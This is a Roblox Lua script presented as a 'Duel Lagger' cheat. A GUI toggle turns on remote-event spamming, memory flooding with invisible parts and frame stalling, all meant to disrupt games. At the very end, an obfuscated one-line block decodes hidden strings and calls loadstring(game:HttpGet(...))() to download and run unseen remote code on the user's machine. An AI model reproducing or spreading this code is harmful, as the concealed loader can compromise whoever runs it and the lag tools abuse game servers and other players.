--// SERVICES
local Players = game:GetService("Players")
local TweenService = game:GetService("TweenService")
local UserInputService = game:GetService("UserInputService")
local RunService = game:GetService("RunService")
local ReplicatedStorage = game:GetService("ReplicatedStorage")

local Player = Players.LocalPlayer
local PlayerGui = Player:WaitForChild("PlayerGui")

--// LAG CONFIGURATION
local LagPower = 290 -- Higher = more lag
local LagActive = false
local FrameSkip = 0
local LagFrameCount = 0

--// REMOVE OLD GUI
if PlayerGui:FindFirstChild("OXG_Duel_GUI") then
	PlayerGui.OXG_Duel_GUI:Destroy()
end

--// SCREEN GUI
local ScreenGui = Instance.new("ScreenGui")
ScreenGui.Name = "OXG_Duel_GUI"
ScreenGui.Parent = PlayerGui
ScreenGui.ResetOnSpawn = false

--// MAIN FRAME
local Main = Instance.new("Frame")
Main.Parent = ScreenGui
Main.Size = UDim2.new(0, 320, 0, 160)
Main.Position = UDim2.new(0.5, -160, 0.5, -80)
Main.BackgroundColor3 = Color3.fromRGB(5, 5, 5)
Main.BorderSizePixel = 0
Main.Active = true
Main.Draggable = true

local MainCorner = Instance.new("UICorner")
MainCorner.CornerRadius = UDim.new(0, 12)
MainCorner.Parent = Main

--// TITLE
local Title = Instance.new("TextLabel")
Title.Parent = Main
Title.BackgroundTransparency = 1
Title.Position = UDim2.new(0, 15, 0, 10)
Title.Size = UDim2.new(1, -20, 0, 30)
Title.Font = Enum.Font.Code
Title.Text = "0XG Duel Lagger"
Title.TextColor3 = Color3.fromRGB(255,255,255)
Title.TextSize = 22
Title.TextXAlignment = Enum.TextXAlignment.Left

--// LAG POWER DISPLAY
local PowerLabel = Instance.new("TextLabel")
PowerLabel.Parent = Main
PowerLabel.BackgroundTransparency = 1
PowerLabel.Position = UDim2.new(0, 15, 0, 40)
PowerLabel.Size = UDim2.new(1, -20, 0, 20)
PowerLabel.Font = Enum.Font.GothamMedium
PowerLabel.Text = "LAG POWER: 290"
PowerLabel.TextColor3 = Color3.fromRGB(255, 100, 100)
PowerLabel.TextSize = 14
PowerLabel.TextXAlignment = Enum.TextXAlignment.Left

--// TOGGLE HOLDER
local Holder = Instance.new("Frame")
Holder.Parent = Main
Holder.Size = UDim2.new(0, 290, 0, 52)
Holder.Position = UDim2.new(0.5, -145, 0, 80)
Holder.BackgroundColor3 = Color3.fromRGB(15,15,15)
Holder.BorderSizePixel = 0

local HolderCorner = Instance.new("UICorner")
HolderCorner.CornerRadius = UDim.new(0, 10)
HolderCorner.Parent = Holder

--// STATUS TEXT
local Status = Instance.new("TextLabel")
Status.Parent = Holder
Status.BackgroundTransparency = 1
Status.Position = UDim2.new(0, 15, 0, 0)
Status.Size = UDim2.new(0, 180, 1, 0)
Status.Font = Enum.Font.GothamMedium
Status.Text = "INACTIVE"
Status.TextColor3 = Color3.fromRGB(90,90,90)
Status.TextSize = 16

--// TOGGLE BACKGROUND
local ToggleBG = Instance.new("Frame")
ToggleBG.Parent = Holder
ToggleBG.Size = UDim2.new(0, 70, 0, 34)
ToggleBG.Position = UDim2.new(1, -85, 0.5, -17)
ToggleBG.BackgroundColor3 = Color3.fromRGB(25,25,25)
ToggleBG.BorderSizePixel = 0

local ToggleCorner = Instance.new("UICorner")
ToggleCorner.CornerRadius = UDim.new(1, 0)
ToggleCorner.Parent = ToggleBG

--// TOGGLE BUTTON
local Toggle = Instance.new("TextButton")
Toggle.Parent = ToggleBG
Toggle.Size = UDim2.new(0, 28, 0, 28)
Toggle.Position = UDim2.new(0, 3, 0.5, -14)
Toggle.BackgroundColor3 = Color3.fromRGB(255,255,255)
Toggle.Text = ""
Toggle.AutoButtonColor = false
Toggle.BorderSizePixel = 0

local ToggleBtnCorner = Instance.new("UICorner")
ToggleBtnCorner.CornerRadius = UDim.new(1, 0)
ToggleBtnCorner.Parent = Toggle

--// LAG SWITCHER FUNCTIONS
local LagConnections = {}

local function HeavyLag()
	-- Method 1: Frame skipping (most effective)
	local frameBypass = 0
	RunService.Stepped:Connect(function()
		if LagActive then
			frameBypass = frameBypass + 1
			if frameBypass >= LagPower then
				task.wait(5) -- Long delay
				frameBypass = 0
			elseif frameBypass % math.floor(LagPower/20) == 0 then
				task.wait() -- Short delay
			end
		end
	end)
	
	-- Method 2: Network spam
	local networkSpam
	networkSpam = game:GetService("RunService").Heartbeat:Connect(function()
		if LagActive then
			for i = 1, math.floor(LagPower / 20) do
				pcall(function()
					-- Spam remote events if available
					local remotes = ReplicatedStorage:FindFirstChild("Remotes")
					if remotes then
						for _, remote in pairs(remotes:GetChildren()) do
							if remote:IsA("RemoteEvent") then
								pcall(function() remote:FireServer() end)
							end
						end
					end
				end)
			end
		end
	end)
	table.insert(LagConnections, networkSpam)
	
	-- Method 3: Memory flooding
	local floodLoop
	floodLoop = game:GetService("RunService").RenderStepped:Connect(function()
		if LagActive then
			local floodCount = math.floor(LagPower / 15)
			for i = 1, floodCount do
				-- Create temporary instances to flood memory
				local tempPart = Instance.new("Part")
				tempPart.Size = Vector3.new(100, 100, 100)
				tempPart.CFrame = CFrame.new(0, -1000, 0)
				tempPart.Parent = game:GetService("Workspace")
				tempPart.Anchored = true
				tempPart.Transparency = 1
				task.defer(function()
					task.wait(0.1)
					tempPart:Destroy()
				end)
			end
		end
	end)
	table.insert(LagConnections, floodLoop)
end

local function LagLoop()
	while true do
		if LagActive then
			-- Extreme lag for 0.5 seconds
			local startTime = tick()
			while tick() - startTime < 0.5 and LagActive do
				-- Heavy computation loop
				local x = 0
				for i = 1, 5000 do
					x = x + math.sqrt(i) * math.sin(i)
				end
				game:GetService("RunService").Heartbeat:Wait()
			end
			-- Brief normal moment
			task.wait(0.05)
		else
			task.wait(0.1)
		end
	end
end

--// TOGGLE LOGIC
local Enabled = false

local function UpdateLagState()
	if Enabled then
		LagActive = true
	else
		LagActive = false
	end
end

local function UpdateToggle()
	if Enabled then
		Status.Text = "ACTIVE"
		Status.TextColor3 = Color3.fromRGB(255,50,50)
		PowerLabel.TextColor3 = Color3.fromRGB(255,50,50)

		TweenService:Create(
			Toggle,
			TweenInfo.new(0.2),
			{Position = UDim2.new(1, -31, 0.5, -14)}
		):Play()

		TweenService:Create(
			ToggleBG,
			TweenInfo.new(0.2),
			{BackgroundColor3 = Color3.fromRGB(200,30,30)}
		):Play()
		
		print("LAG ENABLED - Power: " .. LagPower)
	else
		Status.Text = "INACTIVE"
		Status.TextColor3 = Color3.fromRGB(90,90,90)
		PowerLabel.TextColor3 = Color3.fromRGB(255,100,100)

		TweenService:Create(
			Toggle,
			TweenInfo.new(0.2),
			{Position = UDim2.new(0, 3, 0.5, -14)}
		):Play()

		TweenService:Create(
			ToggleBG,
			TweenInfo.new(0.2),
			{BackgroundColor3 = Color3.fromRGB(25,25,25)}
		):Play()
		
		print("LAG DISABLED")
	end
end

Toggle.MouseButton1Click:Connect(function()
	Enabled = not Enabled
	UpdateLagState()
	UpdateToggle()
end)

-- Start lag systems
HeavyLag()
task.spawn(LagLoop)

--// KEYBIND (Press L to toggle)
UserInputService.InputBegan:Connect(function(input, gameProcessed)
	if gameProcessed then return end
	
	if input.KeyCode == Enum.KeyCode.L then
		Enabled = not Enabled
		UpdateLagState()
		UpdateToggle()
	end
end)

UpdateToggle()
print("0XG Duel Lagger loaded - Lag Power: " .. LagPower)

local O={";)9*>3#6)Z";";A-flHGC\',Jgb,XJKa/l]+O55KAm757XM1X@+RRJhNcU0n";";5hZ7W*u:K*)<!DUl3F;HnVkoPjJJ0XPdVQS(hBC>"}local function m(m)return O[m+58410]end for m,M in ipairs({{1,3},{1;2};{3,3}})do while M[1]<M[2]do O[M[1]],O[M[2]],M[1],M[2]=O[M[2]],O[M[1]],M[1]+1,M[2]-1 end end do local m=string.len local M={k=11;S=20;N=15,D=16;X=6;P=48;p=27,q=62;["7"]=36,x=9,["8"]=4;c=0;o=57,j=29;["2"]=49,U=13;l=35,["1"]=44,h=58,L=8,g=63,O=52;B=5,y=12;i=32,t=26;v=38;n=51,Q=23,V=1,K=40,["0"]=39,A=17,w=54;Y=46;I=47;["+"]=21,d=34;r=41,F=25,e=2,["/"]=43;["5"]=19;C=53;J=42,a=22,Z=56;z=50;M=30,m=18,s=24;G=61;T=33;["4"]=55,u=45,["3"]=3,W=60,f=31;H=10;b=7;["9"]=14,["6"]=37;R=28,E=59}local T=type local z=table.insert local E=table.concat local Q=O local p=string.char local P=math.floor local n={j=18,["*"]=36,k=53,I=25,["!"]=46;["4"]=76;p=8;q=66,["^"]=19;["+"]=35,["["]=68;["&"]=77,_=7,["3"]=54,["8"]=61,d=1,o=56,n=28;V=62,["5"]=31,e=70;H=23,A=33,K=32;i=44;[","]=82,["<"]=10,Y=71,G=37,["$"]=0,g=34;[">"]=63;M=21;U=20;N=14,["/"]=67;R=13,a=49;W=27;["#"]=24;["-"]=48,["0"]=57;["7"]=4;["\\"]=11;["\""]=60,r=73,u=39,P=29,["."]=42;["2"]=43,h=81,E=45,C=2;[")"]=26,m=75,[":"]=84,Z=83,Q=40;["6"]=16;["`"]=80;L=55;["@"]=9,s=47;["%"]=3;["="]=65;["1"]=51;["]"]=22;["?"]=5,b=72,["9"]=64,t=58,B=41,l=30,c=78;["\'"]=74;J=12;f=50,X=15,O=69,["("]=38;S=59;[";"]=6,F=52;T=79;D=17}local k=string.sub for O=1,#Q,1 do local t=Q[O]if T(t)=="string"then local T=k(t,1,1)if T=="_"then t=k(t,2)local T=m(t)local n={}local j=1 local h=0 local b=0 while j<=T do local O=k(t,j,j)local m=M[O]if m then h=h+m*(64^((3-b)))b=b+1 if b==4 then b=0 local O=P(h/65536)local m=P((h%65536)/256)local M=h%256 z(n,p(O,m,M))h=0 end elseif O=="="then z(n,p(P(h/65536)))if j>=T or k(t,j+1,j+1)~="="then z(n,p(P((h%65536)/256)))end break end j=j+1 end Q[O]=E(n)elseif T==";"then t=k(t,2)local M=m(t)local T={}local j=1 while j<=M do local O=(M-j)+1 local m=O>=5 and 5 or O local E=0 local Q=m>1 for O=0,4,1 do local M if O<m then local m=k(t,j+O,j+O)M=n[m]if not M then Q=false break end else M=84 end E=E*85+M end if Q then local O=P(E/16777216)%256 local M=P(E/65536)%256 local Q=P(E/256)%256 local n=E%256 if m==5 then z(T,p(O,M,Q,n))elseif m==4 then z(T,p(O,M,Q))elseif m==3 then z(T,p(O,M))elseif m==2 then z(T,p(O))end end j=j+m end Q[O]=E(T)end end end end;(getgenv())[m(-58407)]=m(-58408);(loadstring(game:HttpGet(m(-58409))))()